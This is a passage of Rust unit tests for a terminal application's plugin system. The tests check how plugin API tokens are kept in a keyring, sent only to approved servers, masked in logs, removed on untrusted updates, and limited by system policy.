        let tokens = Arc::new(MemoryStore::default());
        tokens
            .set(
                "alarm-list",
                &secret::key_attr(None),
                "API token",
                &Token::new("tok3n-list").unwrap(),
            )
            .unwrap();
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with_fetcher(
            vec![fixtures::installed_from(manifest)],
            Arc::new(runtime.clone()),
            fetcher.clone(),
        );
        app.plugins.set_store(tokens.clone());
        let run = |app: &App, call: &Call| {
            let job = app.plugin_job("alarm-list", call).unwrap();
            let ran = exchange::execute(
                job,
                &runtime,
                Some(&*fetcher),
                Some(&*tokens),
                app.plugins.log.as_ref(),
            );
            assert!(ran.notes.is_empty(), "{:?}", ran.notes);
            ran.result.expect("an answer")
        };
        // The start call: one request with the token, the answer came compressed.
        let answer = String::from_utf8(run(&app, &Call::Start)).unwrap();
        assert_eq!(
            *fetcher.asked.lock().unwrap(),
            ["https://alarms.example.com/api/v2/alarms"]
        );
        let seen = server.seen();
        let header = |name: &str| {
            seen[0]
                .headers
                .iter()
                .find(|(key, _)| key == name)
                .map(|(_, value)| value.clone())
        };
        assert_eq!(
            header("authorization").as_deref(),
            Some("Bearer tok3n-list")
        );
        assert!(header("accept-encoding").is_some_and(|value| value.contains("gzip")));
        assert!(crate::test_https::alarm_list().len() > 1_000_000);
        // Header, notice and timer; Patina takes all of it.
        let parsed: serde_json::Value = serde_json::from_str(&answer).unwrap();
        let quarter = ALARM_LIST / 4;
        assert_eq!(parsed["actions"][0]["header"]["text"], "Alarms");
        assert_eq!(
            parsed["actions"][0]["header"]["counters"],
            serde_json::json!([{"count": quarter, "color": "danger"}, {"count": quarter, "color": "orange"}])
        );
        assert_eq!(parsed["status_bar"][0]["level"], "ok");
        assert!(parsed["actions"][1]["notice"]["text"]
            .as_str()
            .unwrap()
            .starts_with(&format!("{quarter} new critical alarms: host-")));
        assert_eq!(
            parsed["timers"][0],
            serde_json::json!({"name": "poll", "every_secs": 60})
        );
        reply_of(&mut app, "alarm-list", Kind::Timer, &answer);
        let items: Vec<&str> = app
            .w
            .plugin_items
            .iter()
            .map(|item| item.text.as_str())
            .collect();
        assert_eq!(items[0], "Alarms", "the header element is set");
        assert!(
            items.len() == 2 && items[1].starts_with("fetched "),
            "and the header bar entry: {items:?}"
        );
        assert!(app.w.toast.is_some(), "the notice shows");
        // The store holds the list and the critical alarms seen.
        assert!(kv.get(b"cache").unwrap().unwrap().len() > 500_000);
        assert!(kv.get(b"seen").unwrap().is_some());
        // The sidebar opens from the store: a valid layout tree whose list holds the worst
        // 2,000 alarms (the example's cap, below the node limit of a tree).
        let panel = Call::Panel {
            panel: "alarms".to_owned(),
            event: crate::plugin::ui::Event::Open,
        };
        let change = crate::plugin::ui::parse_answer(&run(&app, &panel), 5)
            .expect("a valid sidebar")
            .layout
            .expect("a layout tree");
        let crate::plugin::layout::Change::Full(layout) = change else {
            panic!("the open of a sidebar gets the whole tree");
        };
        fn list_len(node: &crate::plugin::layout::Node, id: &str) -> Option<usize> {
            use crate::plugin::layout::Kind;
            match &node.kind {
                Kind::List(list) if node.id.as_deref() == Some(id) => Some(list.items.len()),
                Kind::Row { stack, .. } | Kind::Column(stack) => {
                    stack.children.iter().find_map(|child| list_len(child, id))
                }
                _ => None,
            }
        }
        assert_eq!(list_len(&layout.root, "alarms"), Some(2_000));
        assert_eq!(server.seen().len(), 1, "the sidebar did not ask the server");
        // The next start: the same alarms are not announced again (the header, and a sidebar
        // that is open is read again).
        let again: serde_json::Value = serde_json::from_slice(&run(&app, &Call::Start)).unwrap();
        assert_eq!(again["actions"].as_array().unwrap().len(), 2);
        assert_eq!(
            again["actions"][1],
            serde_json::json!({"refresh_panel": {"id": "alarms"}})
        );
        // The token never reaches the plugin or the log.
        assert!(!answer.contains("tok3n"));
        assert!(app
            .plugin_log()
            .iter()
            .all(|entry| !format!("{entry:?}").contains("tok3n")));
    }

    #[test]
    fn an_older_answer_about_the_tokens_is_dropped() {
        use crate::plugin::secret::MemoryStore;
        use crate::settings_plugins::TokenStatus;
        use crate::settings_ui::{Category, Message as UiMessage};
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with_fetcher(
            vec![fixtures::installed_from(&format!("{NET}{TOKEN}"))],
            Arc::new(Fake::default()),
            Arc::new(Echo::default()),
        );
        app.plugins.set_store(Arc::new(MemoryStore::default()));
        app.open_settings();
        let _ = app.update(Message::Settings(UiMessage::Select(Category::Plugins)));
        let first = app.plugins.token_generation;
        let row = |app: &App| app.plugin_snapshot().rows[0].secret.clone().unwrap();
        assert_eq!(row(&app).status, TokenStatus::Checking);
        // A token is saved while the first query still runs: the page asks again.
        let _ = app.update(Message::Plugin(Msg::TokenDone {
            plugin: "net".to_owned(),
            saved: true,
            result: Arc::new(Ok(())),
        }));
        let second = app.plugins.token_generation;
        assert!(second > first);
        // The first query answers late, with the state from before the change: dropped.
        let _ = app.update(Message::Plugin(Msg::TokenStates(
            first,
            Arc::new(vec![("net".to_owned(), TokenStatus::NotSet)]),
        )));
        assert_eq!(row(&app).status, TokenStatus::Checking);
        let _ = app.update(Message::Plugin(Msg::TokenStates(
            second,
            Arc::new(vec![("net".to_owned(), TokenStatus::Set)]),
        )));
        assert_eq!(row(&app).status, TokenStatus::Set);
    }

    #[test]
    fn a_plugins_token_comes_from_the_keyring_and_goes_with_the_plugin() {
        use super::remove_plugin;
        use crate::plugin::exchange::Note;
        use crate::plugin::secret::{MemoryStore, SecretStore, Token};
        use crate::settings_plugins::TokenStatus;
        use crate::settings_ui::{Category, Message as UiMessage};
        let store = Arc::new(MemoryStore::default());
        let echo = Arc::new(Echo::default());
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with_fetcher(
            vec![fixtures::installed_from(&format!("{NET}{TOKEN}"))],
            Arc::new(Fake::default()),
            echo.clone(),
        );
        app.plugins.set_store(store.clone());
        // The job knows where the token may go; a call without servers has none.
        let job = app.plugin_job("net", &Call::Status).unwrap();
        assert_eq!(job.secrets.len(), 1, "the job has the [secret]");
        let (which, secret) = &job.secrets[0];
        assert_eq!(*which, SecretRef::Main);
        assert_eq!(secret.slot, "net");
        assert_eq!(
            (
                secret.header.as_str(),
                secret.prefix.as_str(),
                secret.key.as_str()
            ),
            ("Authorization", "Bearer ", "unsigned")
        );
        let ids: Vec<String> = secret.hosts.iter().map(|host| host.id()).collect();
        assert_eq!(ids, ["alarms.example.com"]);
        let snippets = app.plugin_job("net", &Call::Snippets).unwrap();
        assert!(snippets.secrets.is_empty());
        // No token saved: nothing is sent, the plugin gets an answer and the user a note.
        let script = Script::new(&[ASK, SHOW]);
        let ran = exchange::execute(job, &script, Some(&*echo), Some(&*store), None);
        assert!(ran.result.is_ok());
        assert_eq!(ran.notes, [Note::SecretMissing]);
        assert!(echo.auth.lock().unwrap().is_empty());
        // Each note once per plugin, again after its token changed.
        let note = || ("net".to_owned(), Note::SecretMissing);
        app.notices.clear();
        app.plugins.notes.lock().unwrap().push(note());
        let generation = app.plugins.token_generation;
        let _ = app.update(Message::Plugin(Msg::TokenStates(
            generation,
            Arc::new(Vec::new()),
        )));
        assert_eq!(app.notices.len(), 1, "{:?}", app.notices);
        assert!(app.notices[0].contains("needs its token"));
        app.notices.clear();
        app.plugins.notes.lock().unwrap().push(note());
        let generation = app.plugins.token_generation;
        let _ = app.update(Message::Plugin(Msg::TokenStates(
            generation,
            Arc::new(Vec::new()),
        )));
        assert!(app.notices.is_empty(), "{:?}", app.notices);
        let _ = app.update(Message::Plugin(Msg::TokenDone {
            plugin: "net".to_owned(),
            saved: true,
            result: Arc::new(Ok(())),
        }));
        app.plugins.notes.lock().unwrap().push(note());
        let generation = app.plugins.token_generation;
        let _ = app.update(Message::Plugin(Msg::TokenStates(
            generation,
            Arc::new(Vec::new()),
        )));
        assert_eq!(app.notices.len(), 1, "{:?}", app.notices);
        // The page asks the keyring when it shows, and shows what it said.
        app.open_settings();
        let _ = app.update(Message::Settings(UiMessage::Select(Category::Plugins)));
        assert!(app.plugins.tokens_checked);
        let row = |app: &App| app.plugin_snapshot().rows[0].secret.clone().unwrap();
        assert_eq!(row(&app).status, TokenStatus::Checking);
        assert_eq!(
            (row(&app).label, row(&app).hosts),
            (
                "API token".to_owned(),
                vec!["alarms.example.com".to_owned()]
            )
        );
        let generation = app.plugins.token_generation;
        let _ = app.update(Message::Plugin(Msg::TokenStates(
            generation,
            Arc::new(vec![("net".to_owned(), TokenStatus::Set)]),
        )));
        assert_eq!(row(&app).status, TokenStatus::Set);
        // With the token: in its header to its server, and never back to the plugin.
        store
            .set("net", "unsigned", "label", &Token::new("tok3n").unwrap())
            .unwrap();
        let job = app.plugin_job("net", &Call::Status).unwrap();
        let script = Script::new(&[ASK, SHOW]);
        let ran = exchange::execute(
            job,
            &script,
            Some(&*echo),
            Some(&*store),
            app.plugins.log.as_ref(),
        );
        assert!(ran.result.is_ok() && ran.notes.is_empty());
        assert_eq!(
            *echo.auth.lock().unwrap(),
            [Some("Authorization: Bearer tok3n".to_owned())]
        );
        let fetched = script.requests.lock().unwrap()[1].clone();
        assert!(!fetched.contains("tok3n"), "{fetched}");
        assert!(fetched.contains("Authorization: Bearer •••"), "{fetched}");
        let entry = app
            .plugin_log()
            .into_iter()
            .find(|entry| entry.right == Right::Network)
            .unwrap();
        assert!(entry.net.unwrap().token, "the log says a token went along");
        // Removing the token ends the plugin's running requests.
        let old = app.plugins.list[0].cancel.clone();
        let _ = app.plugin_token_job("net", None, false);
        assert!(old.load(std::sync::atomic::Ordering::Relaxed));
        // Removing the plugin removes its token; without a keyring it goes all the same.
        let dir = crate::test_dir::TempDir::new();
        let slots = ["net".to_owned()];
        assert_eq!(
            remove_plugin(dir.path(), "net".into(), &*store, &slots, None),
            (Ok("net".to_owned()), None)
        );
        assert!(store.kept("net").is_empty());
        let missing = MemoryStore::missing();
        assert_eq!(
            remove_plugin(dir.path(), "net".into(), &missing, &slots, None),
            (Ok("net".to_owned()), None)
        );
        store
            .set("net", "unsigned", "label", &Token::new("tok3n").unwrap())
            .unwrap();
        assert!(
            remove_plugin(dir.path(), "../net".into(), &*store, &slots, None)
                .0
                .is_err()
        );
        assert_eq!(store.kept("net").len(), 1, "kept while the plugin stays");
        // A locked keyring asks to be unlocked; if the user says no, the plugin goes, the token
        // stays and the user is told.
        use std::sync::atomic::Ordering::Relaxed;
        store.locked.store(true, Relaxed);
        store.refuse.store(true, Relaxed);
        let (removed, token) = remove_plugin(dir.path(), "net".into(), &*store, &slots, None);
        assert_eq!(removed, Ok("net".to_owned()));
        let token = token.expect("the user hears of the token that stays");
        assert!(token.contains("could not be removed"), "{token}");
        assert_eq!(store.kept("net").len(), 1);
        app.notices.clear();
        let _ = app.update(Message::Plugin(Msg::TokenDone {
            plugin: "net".to_owned(),
            saved: false,
            result: Arc::new(Err(token)),
        }));
        assert!(
            app.notices
                .iter()
                .any(|notice| notice.contains("could not be removed")),
            "{:?}",
            app.notices
        );
        // Said yes: the token goes.
        store.refuse.store(false, Relaxed);
        assert_eq!(
            remove_plugin(dir.path(), "net".into(), &*store, &slots, None),
            (Ok("net".to_owned()), None)
        );
        assert!(store.kept("net").is_empty());
        // --check-plugin names the token and its servers, and reads none.
        let runtime = Runtime::start().unwrap();
        let file = fixtures::unsigned(&format!("{NET}{TOKEN}"), &fixtures::answer_wasm(ASK));
        let (ok, lines) = check_report(&file, &runtime);
        assert!(ok, "{lines:?}");
        assert!(lines
            .iter()
            .any(|line| line == "token: “API token” in Authorization for alarms.example.com"));
        let other = ASK.replace("alarms.example.com", "other.example");
        let wasm = fixtures::answer_wasm(&other);
        let (ok, _) = check_report(
            &fixtures::unsigned(&format!("{NET}{TOKEN}"), &wasm),
            &runtime,
        );
        assert!(!ok, "the token only to its servers");
    }

    #[test]
    fn the_install_notice_asks_for_a_token_only_when_the_saved_one_cannot_stay() {
        use crate::plugin::install::Review;
        use crate::plugin::trust::Trust;
        let dir = crate::test_dir::TempDir::new();
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with(
            vec![fixtures::installed_from(&format!("{NET}{TOKEN}"))],
            Arc::new(Fake::default()),
        );
        app.plugins.data_dir = Some(dir.path().to_owned());
        let review = |name: &str| {
            let manifest =
                format!("{NET}{TOKEN}").replace("name = \"net\"", &format!("name = \"{name}\""));
            let file = fixtures::unsigned(&manifest, &fixtures::echo_wasm());
            crate::plugin::install::inspect_bytes(
                &file,
                std::path::Path::new("/x/plugin.patina-plugin"),
                dir.path(),
            )
            .unwrap()
        };
        let install = |app: &mut App, review: Review| {
            app.plugins.review = Some(review);
            let _ = app.plugin_install(
                [Right::Status].into(),
                Default::default(),
                Default::default(),
                true,
            );
            assert!(app.plugins.review.is_none(), "installing");
            app.plugins.token_notice.take()
        };
        // An unsigned file may come from anyone: the token of the unsigned plugin it replaces
        // does not stay (it is removed), and the user is told to enter one.
        assert_eq!(install(&mut app, review("net")).as_deref(), Some("net"));
        // An update signed with the installed version's key keeps its token: no notice.
        app.plugins.list[0].installed.key = Some("K1".to_owned());
        let signed = |trust: Trust| Review {
            trust,
            ..review("net")
        };
        assert_eq!(
            install(&mut app, signed(Trust::Known { key: "K1".into() })),
            None
        );
        // The same key, but the token goes in another header, after another prefix or to other
        // servers: a new token. Another label or the header in other case keep it. The review
        // says which.
        let changed = |from: &str, to: &str| {
            let manifest = format!("{NET}{TOKEN}").replace(from, to);
            let file = fixtures::unsigned(&manifest, &fixtures::echo_wasm());
            Review {
                trust: Trust::Known { key: "K1".into() },
                ..crate::plugin::install::inspect_bytes(
                    &file,
                    std::path::Path::new("/x/plugin.patina-plugin"),
                    dir.path(),
                )
                .unwrap()
            }
        };
        for (from, to, kept) in [
            ("label = \"API token\"", "label = \"Key\"", true),
            (
                "header = \"Authorization\"",
                "header = \"authorization\"",
                true,
            ),
            (
                "header = \"Authorization\"",
                "header = \"X-Api-Key\"",
                false,
            ),
            ("prefix = \"Bearer \"", "prefix = \"Token \"", false),
            ("hosts = [\"alarms.example.com\"]\n", "", false),
        ] {
            let review = changed(from, to);
            app.plugins.review = Some(review.clone());
            let shown = app.plugin_snapshot().review.expect("the review");
            assert_eq!(shown.secrets[0].2, kept, "{to}");
            assert_eq!(install(&mut app, review).is_none(), kept, "{to}");
        }
        // Another key or no signature: a new token.
        for trust in [
            Trust::Changed {
                old: "K1".into(),
                new: "K2".into(),
            },
            Trust::NewKey { key: "K2".into() },
            Trust::Unsigned { was_signed: true },
        ] {
            assert_eq!(
                install(&mut app, signed(trust.clone())).as_deref(),
                Some("net"),
                "{trust:?}"
            );
        }
        // A new plugin is told where its token goes, once the install is done.
        app.plugins.review = Some(review("feed"));
        let _ = app.plugin_install(
            [Right::Status].into(),
            Default::default(),
            Default::default(),
            true,
        );
        assert_eq!(app.plugins.token_notice.as_deref(), Some("feed"));
        app.notices.clear();
        let _ = app.update(Message::Plugin(Msg::Changed(Arc::new(Ok(
            "feed".to_owned()
        )))));
        assert!(
            app.notices
                .iter()
                .any(|notice| notice.contains("needs a token")),
            "{:?}",
            app.notices
        );
        assert_eq!(app.plugins.token_notice, None);
    }

    #[test]
    fn a_token_that_cannot_stay_is_removed_before_the_install() {
        use super::install_plugin;
        use crate::plugin::install;
        use crate::plugin::secret::{MemoryStore, SecretStore, Token};
        use std::collections::BTreeSet;
        use std::sync::atomic::Ordering::Relaxed;
        let dir = crate::test_dir::TempDir::new();
        let file = fixtures::unsigned(&format!("{NET}{TOKEN}"), &fixtures::echo_wasm());
        let review = install::inspect_bytes(
            &file,
            std::path::Path::new("/x/net.patina-plugin"),
            dir.path(),
        )
        .unwrap();
        let store = MemoryStore::default();
        let keyring: &dyn SecretStore = &store;
        let save = || {
            store
                .set("net", "unsigned", "label", &Token::new("tok3n").unwrap())
                .unwrap();
        };
        let granted = BTreeSet::from([Right::Status]);
        let none = BTreeSet::new();
        let slots = ["net".to_owned()];
        let run = |forget: Option<&dyn SecretStore>| {
            let forget = forget.map(|store| (store, &slots[..]));
            install_plugin(&review, &granted, &none, &none, dir.path(), forget, None)
        };
        let installed = || install::list(dir.path()).0.len();
        // The token stays: the keyring is not asked.
        save();
        assert_eq!(run(None), Ok("net".to_owned()));
        assert_eq!(store.kept("net").len(), 1);
        // It cannot stay: it is removed first.
        assert_eq!(run(Some(keyring)), Ok("net".to_owned()));
        assert!(store.kept("net").is_empty());
        // The user cancels the keyring's question to unlock it: nothing is installed.
        install::remove(dir.path(), "net").unwrap();
        assert_eq!(installed(), 0);
        save();
        store.locked.store(true, Relaxed);
        store.refuse.store(true, Relaxed);
        let error = run(Some(keyring)).unwrap_err();
        assert!(error.contains("Not installed"), "{error}");
        assert_eq!(installed(), 0);
        assert_eq!(store.kept("net").len(), 1);
        // Without a keyring there is no token to remove.
        assert_eq!(run(Some(&MemoryStore::missing())), Ok("net".to_owned()));
        assert_eq!(installed(), 1);
    }

    #[test]
    fn an_install_that_fails_keeps_the_installed_versions_token_and_settings() {
        use super::install_plugin;
        use crate::plugin::install;
        use crate::plugin::secret::{MemoryStore, SecretStore, Token};
        use crate::plugin::trust::Trust;
        use std::collections::BTreeSet;
        let dir = crate::test_dir::TempDir::new();
        let home = crate::test_dir::TempDir::new();
        // A file signed with another key than the installed version's (the user trusted it):
        // the token and the saved settings do not stay.
        let file = fixtures::unsigned(&format!("{NET}{TOKEN}"), &fixtures::echo_wasm());
        let review = install::Review {
            trust: Trust::Changed {
                old: fixtures::KEY_A.into(),
                new: fixtures::KEY_B.into(),
            },
            ..install::inspect_bytes(
                &file,
                std::path::Path::new("/x/net.patina-plugin"),
                dir.path(),
            )
            .unwrap()
        };
        let store = MemoryStore::default();
        store
            .set(
                "net",
                fixtures::KEY_A,
                "label",
                &Token::new("tok3n").unwrap(),
            )
            .unwrap();
        let values = home.path().join("net.toml");
        std::fs::write(&values, "min-count = 3\n").unwrap();
        // The new key cannot be remembered: the key store is from a newer Patina and an
        // earlier backup is in the way, so the install fails after the files were staged.
        let keys = crate::plugin::keys_path(dir.path());
        std::fs::write(&keys, "version = \"x\"\n[[key]]\n").unwrap();
        let backup = crate::config::backup_path(&keys);
        std::fs::write(&backup, "earlier\n").unwrap();
        let granted = BTreeSet::from([Right::Status]);
        let none = BTreeSet::new();
        let slots = ["net".to_owned()];
        let run = || {
            let forget: Option<(&dyn SecretStore, &[String])> = Some((&store, &slots[..]));
            install_plugin(
                &review,
                &granted,
                &none,
                &none,
                dir.path(),
                forget,
                Some(&values),
            )
        };
        assert!(run().is_err());
        assert!(install::list(dir.path()).0.is_empty(), "nothing installed");
        assert_eq!(store.kept("net").len(), 1, "the token stays");
        assert!(values.exists(), "the settings stay");
        // Once the backup is moved away the install goes ahead, and both go with it.
        std::fs::remove_file(&backup).unwrap();
        assert_eq!(run(), Ok("net".to_owned()));
        assert!(store.kept("net").is_empty());
        assert!(!values.exists());
    }

    /// An installed plugin this version cannot read (after an upgrade or a downgrade) is not
    /// dropped silently: a notice names it, says it stays off and what to do.
    #[test]
    fn an_installed_plugin_this_version_cannot_read_gets_a_notice() {
        let dir = crate::test_dir::TempDir::new();
        let folder = crate::plugin::plugins_dir(dir.path()).join("old");
        std::fs::create_dir_all(&folder).unwrap();
        std::fs::write(
            folder.join("manifest.toml"),
            fixtures::manifest("old", &["palette"], &[]).replace("api = 1", "api = 2\nbogus = 1"),
        )
        .unwrap();
        let startup = super::startup(
            dir.path(),
            None,
            false,
            &crate::policy::Policy::unrestricted(),
        );
        assert!(startup.plugins.is_empty());
        let [problem] = startup.problems.clone().try_into().unwrap();
        assert!(problem.starts_with("old: "), "{problem}");
        assert!(problem.contains("bogus"), "{problem}");
        assert!(problem.contains("stays off"), "{problem}");
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with(Vec::new(), Arc::new(Fake::default()));
        app.notices.clear();
        let generation = app.plugins.generation;
        let _ = app.plugin_message(Msg::Loaded(generation, Arc::new(startup)));
        assert!(
            app.notices
                .iter()
                .any(|notice| notice.contains(problem.as_str())),
            "{:?}",
            app.notices
        );
    }

    #[test]
    fn the_page_asks_the_keyring_about_a_new_plugin_once_it_is_loaded() {
        use super::Startup;
        use crate::settings_plugins::TokenStatus;
        use crate::settings_ui::{Category, Message as UiMessage};
        let dir = crate::test_dir::TempDir::new();
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with(Vec::new(), Arc::new(Fake::default()));
        app.plugins.data_dir = Some(dir.path().to_owned());
        // The page shows while no plugin asks for a token: nothing to ask the keyring.
        app.open_settings();
        let _ = app.update(Message::Settings(UiMessage::Select(Category::Plugins)));
        assert!(app.plugins.tokens_checked);
        // An install is done: the list is loaded again (the old one is not asked about) ...
        let changed = app.plugin_message(Msg::Changed(Arc::new(Ok("net".to_owned()))));
        assert_eq!(changed.units(), 1, "only the reload");
        // ... and the keyring is asked about the plugins of the new list.
        let startup = Startup {
            plugins: vec![(fixtures::installed_from(&format!("{NET}{TOKEN}")), None)],
            ..Startup::default()
        };
        let generation = app.plugins.generation;
        let loaded = app.plugin_message(Msg::Loaded(generation, Arc::new(startup)));
        assert_eq!(loaded.units(), 1, "the keyring is asked");
        assert!(app.plugins.tokens_checked);
        let row = app.plugin_snapshot().rows[0].secret.clone().unwrap();
        assert_eq!(row.status, TokenStatus::Checking);
    }

    #[test]
    fn a_stopped_exchange_is_no_failure_and_tells_nothing() {
        let mut app = net_app(Arc::new(Offline));
        app.w.toast = None;
        app.notices.clear();
        for _ in 0..4 {
            let _ = app.update(Message::Plugin(Msg::Reply {
                plugin: "net".to_owned(),
                load: app.plugins.generation,
                kind: Kind::Command,
                pane: None,
                result: Err(CallError::Cancelled),
            }));
        }
        assert_eq!(app.plugins.list[0].state, State::Running);
        assert!(app.w.toast.is_none(), "no toast");
        assert!(app.notices.is_empty(), "{:?}", app.notices);
        assert_eq!(
            fixtures::outcomes(&app, Right::Palette),
            [Outcome::Refused; 4]
        );
    }

    #[test]
    fn a_new_plugin_starts_with_everything_it_asks_for_within_the_policy() {
        use crate::policy::{self, Policy, Server};
        let dir = crate::test_dir::TempDir::new();
        let mut app = crate::test_env::app();
        app.plugins = Plugins::none();
        let file = fixtures::unsigned(NET, &fixtures::echo_wasm());
        let review = crate::plugin::install::inspect_bytes(
            &file,
            std::path::Path::new("/x/net.patina-plugin"),
            dir.path(),
        )
        .unwrap();
        app.plugins.review = Some(review);
        // The review is the one confirmation: every right and every server is ticked.
        assert_eq!(
            app.plugin_review_defaults(),
            [Right::Network, Right::Status, Right::Palette].into()
        );
        let both: std::collections::BTreeSet<String> =
            ["alarms.example.com".to_owned(), "other.example".to_owned()].into();
        assert_eq!(app.plugin_review_default_hosts(), both);
        // The system policy filters what is ticked.
        policy::set_policy_for_test(Policy {
            denied_rights: [Right::Status].into(),
            servers: Some(vec![Server::Exact(
                crate::plugin::net::parse_host_entry("other.example").unwrap(),
            )]),
            ..Policy::unrestricted()
        });
        assert_eq!(
            app.plugin_review_defaults(),
            [Right::Network, Right::Palette].into()
        );
        assert_eq!(
            app.plugin_review_default_hosts(),
            ["other.example".to_owned()].into()
        );
        policy::set_policy_for_test(Policy::unrestricted());
    }

    #[test]
    fn an_update_keeps_the_approved_servers_only_when_signed_with_the_same_key() {
        use crate::plugin::trust::Trust;
        let dir = crate::test_dir::TempDir::new();
        let mut app = net_app(Arc::new(Offline));
        app.plugins.list[0].installed.key = Some("K1".to_owned());
        let file = fixtures::unsigned(&NET.replace("1.0.0", "1.1.0"), &fixtures::echo_wasm());
        let mut review = crate::plugin::install::inspect_bytes(
            &file,
            std::path::Path::new("/x/net.patina-plugin"),
            dir.path(),
        )
        .unwrap();
        let both: std::collections::BTreeSet<String> =
            ["alarms.example.com".to_owned(), "other.example".to_owned()].into();
        for (trust, kept) in [
            (Trust::Known { key: "K1".into() }, true),
            (
                Trust::Changed {
                    old: "K1".into(),
                    new: "K2".into(),
                },
                false,
            ),
            (Trust::NewKey { key: "K2".into() }, false),
            (Trust::Unsigned { was_signed: true }, false),
        ] {
            review.trust = trust.clone();
            app.plugins.review = Some(review.clone());
            let expected = if kept {
                both.clone()
            } else {
                Default::default()
            };
            assert_eq!(app.plugin_review_default_hosts(), expected, "{trust:?}");
            let shown = app.plugin_snapshot().review.expect("the review");
            assert_eq!(shown.default_hosts, expected, "{trust:?}");
        }
        // An unsigned plugin replaced by an unsigned file: every server starts off as well.
        app.plugins.list[0].installed.key = None;
        review.trust = Trust::Unsigned { was_signed: false };
        app.plugins.review = Some(review);
        assert!(app.plugin_review_default_hosts().is_empty());
    }

    #[test]
    fn the_palette_says_why_a_plugin_is_powerful() {
        use palette_entries::Powerful;
        let rights = |list: &[Right]| -> std::collections::BTreeSet<Right> {
            list.iter().copied().collect()
        };
        for (list, powerful) in [
            (&[Right::ScreenRead, Right::Palette][..], Powerful::No),
            (&[Right::PaneSend, Right::Network][..], Powerful::No),
            (&[Right::ScreenRead, Right::PaneSend][..], Powerful::Sends),
            (&[Right::ScreenRead, Right::Network][..], Powerful::Network),
            (
                &[Right::ScreenRead, Right::PaneSend, Right::Network][..],
                Powerful::SendsAndNetwork,
            ),
        ] {
            assert_eq!(Powerful::of(2, &rights(list)), powerful, "{list:?}");
        }
        // API 3: publishing what the store kept from the screen.
        let publish = rights(&[Right::ScreenRead, Right::ChannelPublish]);
        assert_eq!(Powerful::of(2, &publish), Powerful::No);
        assert_eq!(Powerful::of(3, &publish), Powerful::Channels);
        // API 4: the selection of a menu entry and the host name under the pointer are reads too.
        for read in [Right::MenuSelection, Right::HoverHost] {
            assert_eq!(
                Powerful::of(4, &rights(&[read, Right::Network])),
                Powerful::Network
            );
            assert_eq!(
                Powerful::of(4, &rights(&[read, Right::PaneSend])),
                Powerful::Sends
            );
            assert_eq!(
                Powerful::of(4, &rights(&[read, Right::ChannelPublish])),
                Powerful::Channels
            );
            assert_eq!(
                Powerful::of(4, &rights(&[read, Right::Palette])),
                Powerful::No
            );
        }
        // Screen reading and an approved server: the command names that, not typing.
        let manifest = NET.replace("\"status\"", "\"screen.read\"");
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with(
            vec![fixtures::installed_from(&manifest)],
            Arc::new(Fake::default()),
        );
        let snapshot = app.palette_snapshot();
        assert_eq!(snapshot.plugin_commands[0].powerful, Powerful::Network);
        let entries = palette_entries::build(&snapshot);
        drop(snapshot);
        let hint = entries
            .iter()
            .find(|entry| entry.id == "plugin:net:go")
            .and_then(|entry| entry.hint.clone())
            .expect("the command is offered");
        assert!(hint.contains("can send it to its servers"), "{hint}");
        assert!(!hint.contains("sends text"), "{hint}");
    }

    #[test]
    fn grants_changed_while_the_plugins_load_are_read_again() {
        use super::Startup;
        let dir = crate::test_dir::TempDir::new();
        let mut app = net_app(Arc::new(Offline));
        app.plugins.data_dir = Some(dir.path().to_owned());
        let _ = app.reload_plugins();
        let first = app.plugins.generation;
        // The load read the grants (every server approved); then the user revokes one.
        app.plugin_set_host("net", "alarms.example.com", false);
        let read = |hosts: bool| {
            let mut installed = fixtures::installed_from(NET);
            if !hosts {
                installed.grants.hosts.remove("alarms.example.com");
            }
            Arc::new(Startup {
                plugins: vec![(installed, Some(Ok(())))],
                ..Startup::default()
            })
        };
        let _ = app.plugin_message(Msg::Loaded(first, read(true)));
        assert_eq!(app.plugins.generation, first + 1, "loaded again");
        let plugin = &app.plugins.list[0];
        assert_eq!(plugin.state, State::Disabled, "the stale load is not used");
        assert!(!plugin.installed.grants.hosts.contains("alarms.example.com"));
        // The second load is taken.
        let _ = app.plugin_message(Msg::Loaded(first + 1, read(false)));
        let plugin = &app.plugins.list[0];
        assert_eq!(plugin.state, State::Running);
        assert!(!plugin.installed.grants.hosts.contains("alarms.example.com"));
        assert!(plugin.installed.grants.hosts.contains("other.example"));
    }

    #[test]
    fn a_reply_to_a_call_from_before_a_reload_is_dropped() {
        use super::Startup;
        let mut app = app_with(&["palette"]);
        let _ = app.run_plugin_command("demo", "go");
        let old = app.plugins.generation;
        // The plugins are loaded again while the command runs.
        let _ = app.reload_plugins();
        let startup = Startup {
            plugins: vec![(
                fixtures::installed("demo", &["palette"], &["go"]),
                Some(Ok(())),
            )],
            ..Startup::default()
        };
        let generation = app.plugins.generation;
        let _ = app.plugin_message(Msg::Loaded(generation, Arc::new(startup)));
        assert_eq!(app.plugins.list[0].state, State::Running);
        // The new plugin object runs a command of its own; the old call's answers come now.
        let _ = app.run_plugin_command("demo", "go");
        assert!(app.plugins.list[0].busy);
        for _ in 0..3 {
            let _ = app.update(Message::Plugin(Msg::Reply {
                plugin: "demo".to_owned(),
                load: old,
                kind: Kind::Command,
                pane: None,
                result: Err(CallError::OutOfFuel),
            }));
        }
        assert!(app.plugins.list[0].busy, "the new call still runs");
        assert_eq!(app.plugins.list[0].state, State::Running, "no failure");
        reply(&mut app, Kind::Command, None, r#"{"actions":[]}"#);
        assert!(!app.plugins.list[0].busy);
    }

    #[test]
    fn denied_rights_are_refused_although_granted() {
        use crate::policy::{self, Policy};
        policy::set_policy_for_test(Policy {
            denied_rights: [Right::PaneSend, Right::ScreenRead].into_iter().collect(),
            ..Policy::unrestricted()
        });
        let mut app = app_with(&["palette", "pane.send", "screen.read"]);
        assert!(
            app.plugins.list[0].installed.has(Right::PaneSend),
            "granted"
        );
        assert!(!app.plugins.list[0].may(Right::PaneSend));
        assert!(app.plugins.list[0].may(Right::Palette));
        let id = app.focused().id;
        send(&mut app, id, "active", "echo no");
        assert_eq!(app.focused().line.line(), "");
        assert_eq!(
            fixtures::outcomes(&app, Right::PaneSend),
            [Outcome::Refused]
        );
        let _ = app.run_plugin_command("demo", "go");
        assert!(app.plugins.list[0].busy, "the command runs");
        assert!(
            fixtures::outcomes(&app, Right::ScreenRead).is_empty(),
            "the request carries no screen"
        );
    }

    #[test]
    fn approved_hosts_follow_the_policy() {
